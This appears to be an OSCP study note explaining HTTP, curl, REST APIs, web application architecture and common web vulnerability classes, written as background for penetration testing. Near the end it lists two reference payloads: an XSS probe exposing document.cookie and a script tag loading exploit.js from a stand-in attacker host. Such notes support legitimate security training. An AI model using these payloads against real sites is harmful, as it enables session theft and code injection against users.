---
title: Web fundamentals (HTTP and web applications)
description: HTTP/HTTPS requests and responses, curl usage, and web application
  architecture — the background needed before attacking a web target.
tags:
  - oscp
  - academy
  - initial-access
  - web
  - http
type: academy-note
references:
  - '[[OSCP/03-Initial-Access/Web/02-Web-Discovery-and-Access-Control]]'
  - '[[OSCP/Reference/Web]]'
  - '[[Writeups/HTB-Machines/Alert]]'
  - '[[Writeups/HTB-Machines/CCTV-Writeup]]'
---

# Web fundamentals (HTTP and web applications)

[[OSCP/03-Initial-Access/README|Phase guide]] · [[OSCP/Reference/Web|Web reference]] · attack techniques live in [[OSCP/03-Initial-Access/Web/02-Web-Discovery-and-Access-Control|the Web/ notes]]

Background for attacking a web target: how HTTP works, how to drive it from the
command line with `curl`, and how web applications are put together. Use the
`Web/` technique notes for the actual exploitation paths.

## HTTP and HTTPS

HTTP (Hyper Text Transfer Protocol) is the application-layer protocol for web
resources; default port **80**. HTTPS is HTTP over TLS on port **443**: a
certificate-backed key exchange encrypts the session and defends against
man-in-the-middle attacks.

### URL anatomy

```text
http://admin:password@domain.tld:80/dashboard.php?login=true#status
```

| Part                 | Example            | Meaning                                                        |
|----------------------|--------------------|---------------------------------------------------------------|
| scheme               | `http://`          | protocol the client speaks                                     |
| user (optional)      | `admin:password`   | credentials (`user:pass`) for authentication                  |
| host                 | `domain.tld`       | hostname or IP address                                         |
| port (optional)      | `80`               | defaults to 80 (HTTP) / 443 (HTTPS)                            |
| path                 | `/dashboard.php`   | file or directory (defaults to `index.html`)                  |
| query string         | `?login=true`      | `param=value` pairs, joined with `&`                          |
| fragment             | `#status`          | client-side anchor within the page; never sent to the server  |

Only the scheme and host are mandatory.

### Request flow

1. The browser resolves the host to an IP — checking `/etc/hosts` first, then DNS.
2. It opens a connection to the port (80/443) and sends a request for the path.
3. The server processes it and returns a response; `/` usually maps to an index file.
4. A successful fetch returns **200 OK** and the browser renders the body.

## Requests and responses

A request starts with a request line, then headers, a blank line, and an
optional body:

```http
GET /users/login.html HTTP/1.1
```

- `GET` — method · `/users/login.html` — path · `HTTP/1.1` — version

A response starts with a status line:

```http
HTTP/1.1 200 OK
```

HTTP/1.x is clear text with newline-separated fields; HTTP/2 sends the same
information as binary. See response bodies with `curl -v` or the browser
dev-tools **Network** tab.

### Methods

| Method    | Purpose                                                        |
|-----------|---------------------------------------------------------------|
| `GET`     | retrieve a resource (parameters in the query string)          |
| `POST`    | send data in the request body (text, files, binary)           |
| `HEAD`    | like GET but headers only (e.g. to check length)              |
| `PUT`     | create/replace a resource                                     |
| `DELETE`  | delete a resource                                             |
| `OPTIONS` | list the methods the server accepts                           |
| `PATCH`   | partially modify a resource                                   |

### Status codes

| Class | Meaning       | Common examples            |
|-------|---------------|----------------------------|
| 1xx   | informational |                            |
| 2xx   | success       | `200 OK`                   |
| 3xx   | redirect      | `301`, `302`               |
| 4xx   | client error  | `401`, `403`, `404`        |
| 5xx   | server error  | `500`, `502`               |

### Headers

- **General** — describe the message (date, connection status).
- **Entity** — describe the body (`Content-Type`, `Content-Length`, `Content-Encoding`).
- **Request** — client context (`Host`, `User-Agent`, `Cookie`).
- **Response** — server context (`Server`, `WWW-Authenticate`, `Set-Cookie`).
- **Security** — browser policy (`Content-Security-Policy`, `Strict-Transport-Security`).

## curl essentials

`curl` (Client URL) sends raw web requests from the command line — no
HTML/JS/CSS rendering, just the raw response.

```bash
curl -sO http://domain.tld/index.html     # download a file (-s silences progress)
curl -k https://domain.tld                 # skip TLS cert validation
curl -v http://domain.tld                  # verbose: show request + response
curl -A 'Mozilla/5.0' https://domain.tld   # set a custom User-Agent
```

### Authentication with curl

```bash
# HTTP basic auth (inline, or as a pre-encoded header)
curl -v http://admin:admin@<RHOST>:<PORT>/
curl -H 'Authorization: Basic YWRtaW46YWRtaW4=' http://<RHOST>:<PORT>/

# POST login form, then reuse the returned session cookie
curl -X POST -d 'username=admin&password=admin' http://<RHOST>:<PORT>/ -i
curl -b 'PHPSESSID=<value>' http://<RHOST>:<PORT>/
curl -H 'Cookie: PHPSESSID=<value>' http://<RHOST>:<PORT>/

# JSON body (set the Content-Type)
curl -X POST -H 'Content-Type: application/json' \
  -d '{"search":"london"}' http://<RHOST>:<PORT>/search.php
```

Basic auth failures return **401 Unauthorized**. Modern apps more often use
tokens (e.g. JWT) instead of basic auth.

## APIs and CRUD

APIs (Application Programming Interfaces) let clients and microservices talk to
an application. CRUD maps the four data operations onto HTTP methods:

| Operation | Method   |
|-----------|----------|
| Create    | `POST`   |
| Read      | `GET`    |
| Update    | `PUT`    |
| Delete    | `DELETE` |

```bash
# update an entry (remember Content-Type for a JSON body)
curl -X PUT -H 'Content-Type: application/json' \
  -d '{"city_name":"New_City","country_name":"HTB"}' \
  http://<RHOST>:<PORT>/api.php/city/london
```

- **REST** — the common style; uses JSON over the standard HTTP methods.
- **SOAP** — older, XML-over-HTTP; verbose and harder to work with at scale.

## Web application architecture

A web application is a dynamic, client–server program that renders different
pages per user and action — unlike a static website. It is platform-independent
(the browser is the client) but depends on constant availability and
connectivity.

### Three-tier model

| Tier         | Role                                                   | Tech              |
|--------------|--------------------------------------------------------|-------------------|
| Presentation | UI in the browser                                      | HTML, CSS, JS     |
| Application  | request handling, authorization, business logic        | server framework  |
| Data         | storage and retrieval                                  | database          |

### Infrastructure models

- **Client–server** — one (or more) servers host the app; the client renders the UI.
- **Single server** — app and data on one host; simplest and most fragile.
- **Many servers → one database** — basic segmentation.
- **Many servers → many databases** — adds load balancing/replication.
- **Serverless / microservices** — small, independent, stateless services
  (registration, search, payments, …), each with its own data, composed into one
  app (service-oriented architecture).

### Back-end stacks and servers

Common stacks: **LAMP** (Linux/Apache/MySQL/PHP), **WAMP** (Windows),
**MAMP** (macOS), **WINS** (Windows/IIS/.NET/SQL), **XAMPP** (cross-platform).
Common web servers: **Apache**, **Nginx**, **IIS**. Common frameworks:
Laravel, ASP.NET, Spring, Django, Express.

### Databases

- **Relational (SQL)** — tables, rows/columns, schemas, keys (MySQL, PostgreSQL, MSSQL).
- **Non-relational (NoSQL)** — no fixed schema; key-value, document, wide-column,
  or graph stores (MongoDB, Elasticsearch). Document stores hold records as JSON:

  ```json
  {
    "100001": { "date": "01-01-2021", "content": "Welcome to this web application." },
    "100002": { "date": "02-01-2021", "content": "First post on this web app." }
  }
  ```

## Common web vulnerabilities

Enumerate the attack surface, then follow the matching technique note. A single
SQL injection can dump an AD user list for a password spray — web and AD skills
feed each other.

| Class                 | One-line idea                                             | Technique note                                                            |
|-----------------------|----------------------------------------------------------|---------------------------------------------------------------------------|
| SQL injection         | input reaches a SQL query                                 | [[OSCP/03-Initial-Access/Web/01-SQL-Injection-Path\|SQL injection]]        |
| Command injection     | input reaches a system command                            | [[OSCP/03-Initial-Access/Web/04-Command-Injection\|Command injection]]     |
| File inclusion (LFI/RFI) | a parameter names a file/path                           | [[OSCP/03-Initial-Access/Web/05-LFI-RFI-to-RCE\|LFI and RFI to RCE]]       |
| File upload           | an upload is processed server-side                         | [[OSCP/03-Initial-Access/Web/03-File-Upload-and-Execution\|File upload]]   |
| SSTI                  | input is rendered in a server-side template               | [[OSCP/03-Initial-Access/Web/06-SSTI\|SSTI]]                               |
| Broken access control | IDOR, mass assignment, auth bypass (e.g. editing `roleid`) | [[OSCP/03-Initial-Access/Web/02-Web-Discovery-and-Access-Control\|Access control]] |
| XSS                   | unfiltered input reflected into the page                  | [[OSCP/Reference/Web\|Web reference]]                                      |
| CSRF                  | forged state-changing request in a victim's session       | [[OSCP/Reference/Web\|Web reference]]                                      |

Reference payloads (test only in scope):

```html
<!-- reflected XSS probe -->
"><img src=/ onerror=alert(document.cookie)>
<!-- CSRF via injected script -->
"><script src=//attacker.tld/exploit.js></script>
```

URLs may only carry ASCII, so other characters are percent-encoded (space →
`%20`, `%` → `%25`, …). See the [full table](https://www.w3schools.com/tags/ref_urlencode.asp).

## Related notes

- [[OSCP/03-Initial-Access/Web/02-Web-Discovery-and-Access-Control|Web discovery and access control]] — map inputs and find the smallest reproducible request.
- [[OSCP/Reference/Web|Web reference]] — command-level payloads and bypasses.
- [[OSCP/03-Initial-Access/Credential-Attacks|Credential attacks]] — login forms and password reuse.
- [[Writeups/HTB-Machines/Alert|Alert]], [[Writeups/HTB-Machines/CCTV-Writeup|CCTV]] — web footholds in practice.
